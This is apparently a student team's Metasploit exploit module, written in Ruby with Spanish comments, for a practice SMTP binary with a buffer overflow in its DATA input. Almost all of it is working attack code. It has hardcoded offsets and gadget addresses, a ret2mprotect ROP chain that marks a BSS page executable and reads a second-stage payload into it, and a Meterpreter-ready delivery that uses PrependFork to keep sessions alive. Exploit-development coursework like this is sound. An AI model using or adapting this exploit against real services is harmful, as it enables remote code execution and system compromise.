##
# Modulo de explotacion para Metasploit - Equipo 09
# Buffer Overflow en el servicio SMTP (binario de practicas)
#
# Idea general: el binario es ELF 32-bit estatico y tiene NX activo, asi que
# NO podemos ejecutar codigo en la pila. En su lugar usamos una cadena ROP
# "ret2mprotect" que hace tres cosas, una detras de otra:
#
#   1) mprotect(Page, 0x1000, 7)  -> convierte una pagina del BSS en RWX
#   2) read(0, Buf, 0x400)        -> lee el payload desde el socket al BSS
#   3) ret -> Buf                 -> salta al payload que acabamos de leer
#
# Como la pagina ya es ejecutable, el payload (cualquiera de Metasploit,
# incluido Meterpreter) corre sin problema.
##

class MetasploitModule < Msf::Exploit::Remote
  Rank = GreatRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'        => 'SMTP Buffer Overflow ret2mprotect (SSI Equipo 09)',
      'Description' => %q{
        Desbordamiento de buffer en la entrada DATA del servicio SMTP
        (ELF 32-bit estatico, NX activo). Una cadena ROP ret2mprotect
        hace ejecutable una pagina del BSS, lee en ella el payload con
        read() y salta a el, permitiendo ejecutar cualquier payload de
        Metasploit.
      },
      'Author'      => ['Equipo 09'],
      'License'     => MSF_LICENSE,
      'Platform'    => 'linux',
      'Arch'        => ARCH_X86,
      'Payload'     => {
        'Space'    => 0x400,   # como mucho lo que lee el read() de la 2a etapa
        'BadChars' => ''       # el payload lo recoge read(), no lo lee SMTP:
                               # no se parsea como texto -> no hay bytes malos
      },
      'DefaultOptions' => {
        # Meterpreter es un payload "staged": descarga ~1MB y lo ejecuta DENTRO
        # del proceso explotado, que esta corrupto y puede caerse durante la
        # descarga (sesion "Died"). PrependFork antepone un fork() para que el
        # payload corra en un proceso hijo propio y sobreviva aunque el proceso
        # smtp original muera. Lo dejamos activado por defecto para que el modulo
        # funcione de forma fiable "tal cual", sin configuracion manual extra.
        'PrependFork' => true
      },
      'Targets'     => [
        [ 'Linux x86 - smtp1.32.bin (Equipo 09)',
          {
            'Offset'   => 396,          # bytes de relleno hasta sobrescribir EIP
            'Mprotect' => 0x0807eca0,   # direccion de la funcion mprotect()
            'Read'     => 0x0807d730,   # direccion de la funcion read()
            'PopRet'   => 0x0807fbfc,   # gadget: add esp,0xc ; ret
            'Page'     => 0x08110000,   # pagina del BSS (alineada a 0x1000)
            'Buf'      => 0x08110800    # donde escribimos y ejecutamos el payload
          }
        ]
      ],
      'DefaultTarget'  => 0,
      'DisclosureDate' => '2026-01-01'
    ))

    register_options([ Opt::RPORT(4209) ])
  end

  # Construye la cadena ROP como una lista de valores de 32 bits y la empaqueta
  # de una sola vez con pack('V*') (V = entero de 32 bits en little-endian).
  #
  # El gadget PopRet (add esp,0xc ; ret) aparece despues de cada "llamada":
  # limpia de la pila los 3 argumentos que acabamos de usar y encadena con la
  # siguiente funcion.
  def build_rop
    t = target
    [
      # --- mprotect(Page, 0x1000, 7): hace la pagina del BSS legible/escribible/ejecutable
      t['Mprotect'],
      t['PopRet'],              # al volver mprotect, limpia sus 3 args
      t['Page'], 0x1000, 7,     #   addr, len (1 pagina), prot (RWX)

      # --- read(0, Buf, 0x400): mete el payload del socket en el BSS
      t['Read'],
      t['PopRet'],              # al volver read, limpia sus 3 args
      0, t['Buf'], 0x400,       #   fd 0 (el socket via socat), buffer, nº bytes

      # --- salto final: read retorna aqui y ejecutamos el payload
      t['Buf']
    ].pack('V*')
  end

  # Lee la respuesta del servidor sin bloquearse si cierra la conexion.
  def read_reply
    sock.get_once(-1, 3)
  rescue ::EOFError, ::Rex::ConnectionError
    nil
  end

  def exploit
    rop = build_rop

    # Las direcciones de los gadgets son fijas. Si alguna contuviera un 0x0a
    # (salto de linea), SMTP cortaria ahi la linea y romperia la cadena ROP.
    if rop.include?("\x0a")
      fail_with(Failure::BadConfig, 'La cadena ROP contiene 0x0a (salto de linea)')
    end

    connect
    read_reply                                   # saludo inicial del servidor

    # Conversacion SMTP minima hasta llegar a la entrada vulnerable (DATA)
    sock.put("MAIL FROM: a\n"); read_reply
    sock.put("RCPT TO: b\n");   read_reply
    sock.put("DATA\n");         read_reply

    # 1a etapa: relleno hasta EIP + cadena ROP, enviado como una linea mas
    overflow = rand_text_alpha(target['Offset']) + rop
    print_status("Enviando overflow + ROP (#{overflow.length} bytes)...")
    sock.put(overflow + "\n")
    sock.put(".\n")                              # fin de DATA -> la funcion vulnerable retorna
    Rex.sleep(1)                                 # margen para que el read() del objetivo este listo

    # 2a etapa: el gadget read() recoge estos bytes del mismo socket (fd 0)
    print_status("Enviando payload (#{payload.encoded.length} bytes)...")
    sock.put(payload.encoded)

    handler
    # Damos tiempo a que el stage completo (meterpreter ~1MB) llegue y la sesion
    # quede establecida antes de que el modulo cierre la conexion y haga limpieza.
    Rex.sleep(8)
  end
end